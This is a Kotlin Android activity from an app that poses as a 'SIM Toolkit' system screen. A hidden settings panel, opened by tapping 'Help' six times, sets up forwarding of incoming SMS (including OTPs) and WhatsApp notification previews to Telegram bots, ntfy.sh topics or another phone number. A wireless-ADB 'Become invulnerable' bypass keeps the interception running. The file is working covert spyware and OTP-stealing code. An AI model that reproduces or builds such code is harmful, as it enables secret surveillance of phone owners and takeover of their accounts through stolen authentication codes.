package com.onion.yesmyes

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.Typeface
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.telephony.SubscriptionManager
import android.text.InputType
import android.view.ViewGroup.LayoutParams.MATCH_PARENT
import android.view.ViewGroup.LayoutParams.WRAP_CONTENT
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationManagerCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private var waStatus: TextView? = null
    private var helpTapCount = 0
    private var helpWindowStart = 0L
    private val helpTapTarget = 6
    private val helpWindowMs = 2500L
    private val handler = Handler(Looper.getMainLooper())

    private fun updateWaStatus() {
        val prefs = getSharedPreferences("cfg", MODE_PRIVATE)
        val granted = NotificationManagerCompat.getEnabledListenerPackages(this).contains(packageName)
        waStatus?.text = when {
            !prefs.getBoolean("use_whatsapp", false) -> ""
            granted -> "Notification access granted - WhatsApp forwarding is active."
            else -> "Notification access NOT granted yet. Tap the button below and enable it for this app."
        }
    }

    override fun onResume() {
        super.onResume()
        updateWaStatus()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        try {
            supportActionBar?.hide()
            showSimToolkitMenu()
        } catch (e: Exception) {
            val tv = TextView(this).apply {
                text = "Startup error:\n${e.javaClass.simpleName}: ${e.message}"
                setTextColor(0xFFFF6666.toInt())
                textSize = 14f
                setPadding(32, 64, 32, 32)
            }
            setContentView(tv)
        }
    }

    private fun getSimInfoLines(): List<String> {
        val lines = mutableListOf<String>()
        try {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE)
                != PackageManager.PERMISSION_GRANTED
            ) {
                lines.add("Permission needed to read SIM info")
                return lines
            }
            val sm = getSystemService(SubscriptionManager::class.java) ?: return listOf("No subscription manager")
            val subs = sm.activeSubscriptionInfoList
            if (subs.isNullOrEmpty()) {
                lines.add("No active SIMs found")
                return lines
            }
            for (sub in subs) {
                val slot = sub.simSlotIndex + 1
                val carrier = sub.carrierName?.toString() ?: "Unknown"
                val number = sub.number?.takeIf { it.isNotBlank() } ?: "No number"
                lines.add("Slot $slot · $carrier · $number")
            }
        } catch (e: Exception) {
            lines.add("Could not read SIM info")
        }
        return lines
    }

    private fun showSimToolkitMenu() {
        val pad = (16 * resources.displayMetrics.density).toInt()
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.BLACK)
            setPadding(pad, pad * 2, pad, pad)
        }
        fun menuItem(label: String, onClick: () -> Unit): TextView {
            return TextView(this).apply {
                text = label
                textSize = 18f
                setTextColor(Color.WHITE)
                setPadding(pad, pad, pad, pad)
                setOnClickListener { onClick() }
            }
        }
        val title = TextView(this).apply {
            text = "SIM Toolkit"
            textSize = 20f
            setTypeface(typeface, Typeface.BOLD)
            setTextColor(Color.WHITE)
            setPadding(pad, pad, pad, pad * 2)
        }
        root.addView(title)
        getSimInfoLines().forEach { line ->
            root.addView(TextView(this).apply {
                text = line
                textSize = 14f
                setTextColor(0xFFAAAAAA.toInt())
                setPadding(pad, pad / 4, pad, pad / 4)
            })
        }
        root.addView(menuItem("Help") { onHelpTapped() })
        setContentView(root)
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE)
            != PackageManager.PERMISSION_GRANTED
        ) {
            val phonePerms = mutableListOf(Manifest.permission.READ_PHONE_STATE)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                phonePerms.add(Manifest.permission.READ_PHONE_NUMBERS)
            }
            ActivityCompat.requestPermissions(this, phonePerms.toTypedArray(), 2)
        }
    }

    private fun onHelpTapped() {
        val now = System.currentTimeMillis()
        if (now - helpWindowStart > helpWindowMs) {
            helpTapCount = 0
            helpWindowStart = now
        }
        helpTapCount++
        if (helpTapCount >= helpTapTarget) {
            helpTapCount = 0
            showRealSettings()
        }
    }

    private fun showRealSettings() {
        val prefs = getSharedPreferences("cfg", MODE_PRIVATE)
        supportActionBar?.show()
        supportActionBar?.title = "Settings"
        val pad = (24 * resources.displayMetrics.density).toInt()
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad, pad, pad)
        }
        fun sectionLabel(text: String) = TextView(this).apply {
            this.text = text
            textSize = 16f
            setTypeface(typeface, Typeface.BOLD)
            setPadding(0, pad, 0, pad / 4)
        }
        val deviceNameField = EditText(this).apply {
            hint = android.os.Build.MODEL
            setText(prefs.getString("device_name", ""))
        }
        val useNtfyBox = CheckBox(this).apply {
            text = "Forward via ntfy.sh  (Recommended)"
            isChecked = prefs.getBoolean("use_ntfy", false)
            setTextColor(0xFF4CAF50.toInt())
        }
        val ntfyTopicField = EditText(this).apply {
            hint = "ntfy topic (e.g. my-sms-xyz123)"
            setText(prefs.getString("ntfy_topic", ""))
        }
        val ntfyNote = TextView(this).apply {
            text = "Subscribe to the same topic in the ntfy app. Publish /start or /stop to control forwarding."
            textSize = 13f
            setPadding(0, 0, 0, pad / 4)
        }
        val useSmsBox = CheckBox(this).apply {
            text = "Forward via SMS"
            isChecked = prefs.getBoolean("use_sms", false)
        }
        val smsTargetField = EditText(this).apply {
            hint = "Forward to phone number"
            inputType = InputType.TYPE_CLASS_PHONE
            setText(prefs.getString("sms_target", ""))
        }
        val useTelegramBox = CheckBox(this).apply {
            text = "Forward via Telegram"
            isChecked = prefs.getBoolean("use_telegram", false)
        }
        val telegramWarning = TextView(this).apply {
            text = "Telegram may flag bots that forward OTPs."
            setTextColor(0xFFE0A030.toInt())
            textSize = 13f
        }
        val tokenField = EditText(this).apply {
            hint = "Bot token (from @BotFather)"
            setText(prefs.getString("bot_token", ""))
        }
        val chatIdField = EditText(this).apply {
            hint = "Chat ID (from @userinfobot)"
            setText(prefs.getString("chat_id", ""))
        }
        val useWhatsAppBox = CheckBox(this).apply {
            text = "Forward WhatsApp messages"
            isChecked = prefs.getBoolean("use_whatsapp", false)
        }
        val waNote = TextView(this).apply {
            text = "Needs Notification access. Only preview is forwarded."
            textSize = 13f
        }
        val waGrant = Button(this).apply {
            text = "Grant notification access"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            }
        }
        waStatus = TextView(this).apply { textSize = 13f }

        val invulnNote = TextView(this).apply {
            text = "On Samsung / MI phones the SMS receiver can be killed.\n" +
                "1) Developer options → Wireless debugging ON\n" +
                "2) Pair with pairing code (note code + port)\n" +
                "3) Enter them and tap Become invulnerable"
            textSize = 13f
            setPadding(0, 0, 0, pad / 4)
        }
        val invulnStatus = TextView(this).apply {
            textSize = 12f
            setTextColor(0xFFCCCCCC.toInt())
            setPadding(0, 0, 0, pad / 4)
        }
        val pairingCodeField = EditText(this).apply {
            hint = "Wireless pairing code (6 digits)"
            inputType = InputType.TYPE_CLASS_NUMBER
            setText(prefs.getString("adb_pairing_code", ""))
        }
        val adbPortField = EditText(this).apply {
            hint = "Pairing port"
            inputType = InputType.TYPE_CLASS_NUMBER
            setText(prefs.getString("adb_pairing_port", ""))
        }
        val wirelessBtn = Button(this).apply {
            text = "Become invulnerable (Wireless ADB)"
            setOnClickListener {
                try {
                    val code = pairingCodeField.text.toString().trim()
                    val portStr = adbPortField.text.toString().trim()
                    prefs.edit()
                        .putString("adb_pairing_code", code)
                        .putString("adb_pairing_port", portStr)
                        .apply()
                    invulnStatus.text = "Working…"
                    try {
                        startActivity(Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS))
                    } catch (_: Exception) {
                        Toast.makeText(this@MainActivity, "Open Developer options → Wireless debugging", Toast.LENGTH_LONG).show()
                    }
                    Thread {
                        try {
                            val result = WirelessAdbHelper.applyBypass(this@MainActivity, code, portStr)
                            runOnUiThread { invulnStatus.text = result }
                        } catch (e: Exception) {
                            runOnUiThread { invulnStatus.text = "Error: ${e.message}" }
                        }
                    }.start()
                } catch (e: Exception) {
                    invulnStatus.text = "Error: ${e.message}"
                }
            }
        }

        val toggle = CheckBox(this).apply {
            text = "Forwarding enabled"
            isChecked = prefs.getBoolean("enabled", false)
            textSize = 16f
            setPadding(0, pad / 2, 0, pad / 4)
        }
        val save = Button(this).apply { text = "Save" }
        val test = Button(this).apply { text = "Send test message" }
        val hide = Button(this).apply { text = "Hide settings" }
        val status = TextView(this).apply { textSize = 13f }

        fun saveCfg() {
            prefs.edit()
                .putString("device_name", deviceNameField.text.toString().trim())
                .putBoolean("use_sms", useSmsBox.isChecked)
                .putString("sms_target", smsTargetField.text.toString().trim())
                .putBoolean("use_telegram", useTelegramBox.isChecked)
                .putString("bot_token", tokenField.text.toString().trim())
                .putString("chat_id", chatIdField.text.toString().trim())
                .putBoolean("use_ntfy", useNtfyBox.isChecked)
                .putString("ntfy_topic", ntfyTopicField.text.toString().trim())
                .putBoolean("enabled", toggle.isChecked)
                .putBoolean("use_whatsapp", useWhatsAppBox.isChecked)
                .putString("adb_pairing_code", pairingCodeField.text.toString().trim())
                .putString("adb_pairing_port", adbPortField.text.toString().trim())
                .apply()
        }

        save.setOnClickListener {
            if (!hasPerms()) { askPerms(); return@setOnClickListener }
            saveCfg()
            if (useTelegramBox.isChecked) {
                TelegramSender.announce(
                    tokenField.text.toString().trim(),
                    chatIdField.text.toString().trim(),
                    TelegramSender.effectiveDeviceName(this),
                    toggle.isChecked
                )
            }
            Toast.makeText(this, "Saved", Toast.LENGTH_SHORT).show()
        }

        test.setOnClickListener {
            saveCfg()
            val deviceName = TelegramSender.effectiveDeviceName(this)
            var firedAny = false
            if (useTelegramBox.isChecked) {
                val token = tokenField.text.toString().trim()
                val chatId = chatIdField.text.toString().trim()
                if (token.isNotEmpty() && chatId.isNotEmpty()) {
                    firedAny = true
                    status.text = "Sending via Telegram..."
                    TelegramSender.send(token, chatId, "Test message ($deviceName)") { ok, msg ->
                        runOnUiThread {
                            status.text = "Telegram: " + (if (ok) "Sent!" else "Failed: $msg")
                        }
                    }
                }
            }
            if (useNtfyBox.isChecked) {
                val topic = ntfyTopicField.text.toString().trim()
                if (topic.isNotEmpty()) {
                    firedAny = true
                    NtfySender.send(topic, "Test message ($deviceName)", title = deviceName) { ok, msg ->
                        runOnUiThread {
                            val prev = status.text.toString()
                            status.text = prev + "\nntfy: " + (if (ok) "Sent!" else "Failed: $msg")
                        }
                    }
                }
            }
            if (!firedAny) {
                Toast.makeText(this, "Enable and fill in at least one channel first", Toast.LENGTH_SHORT).show()
            }
        }

        hide.setOnClickListener {
            supportActionBar?.hide()
            showSimToolkitMenu()
        }

        listOf(
            sectionLabel("Device"), deviceNameField,
            sectionLabel("ntfy.sh"), useNtfyBox, ntfyTopicField, ntfyNote,
            sectionLabel("SMS"), useSmsBox, smsTargetField,
            sectionLabel("Telegram"), useTelegramBox, telegramWarning, tokenField, chatIdField,
            sectionLabel("WhatsApp"), useWhatsAppBox, waNote, waGrant, waStatus!!,
            sectionLabel("Make invulnerable (Samsung / MI)"), invulnNote,
            pairingCodeField, adbPortField, wirelessBtn, invulnStatus,
            toggle, save, test, hide, status
        ).forEach {
            root.addView(it, LinearLayout.LayoutParams(MATCH_PARENT, WRAP_CONTENT))
        }
        setContentView(ScrollView(this).apply { addView(root) })
        if (!hasPerms()) askPerms()
        updateWaStatus()

        val savedToken = prefs.getString("bot_token", "")?.trim().orEmpty()
        val savedChatId = prefs.getString("chat_id", "")?.trim().orEmpty()
        if (prefs.getBoolean("use_telegram", false) && savedToken.isNotEmpty() && savedChatId.isNotEmpty()) {
            TelegramSender.announce(
                savedToken,
                savedChatId,
                TelegramSender.effectiveDeviceName(this),
                prefs.getBoolean("enabled", false)
            )
        }
    }

    private val perms = arrayOf(Manifest.permission.RECEIVE_SMS, Manifest.permission.SEND_SMS)

    private fun hasPerms() = perms.all {
        ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
    }

    private fun askPerms() = ActivityCompat.requestPermissions(this, perms, 1)

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 2 && grantResults.isNotEmpty() &&
            grantResults[0] == PackageManager.PERMISSION_GRANTED
        ) {
            showSimToolkitMenu()
        }
    }
}
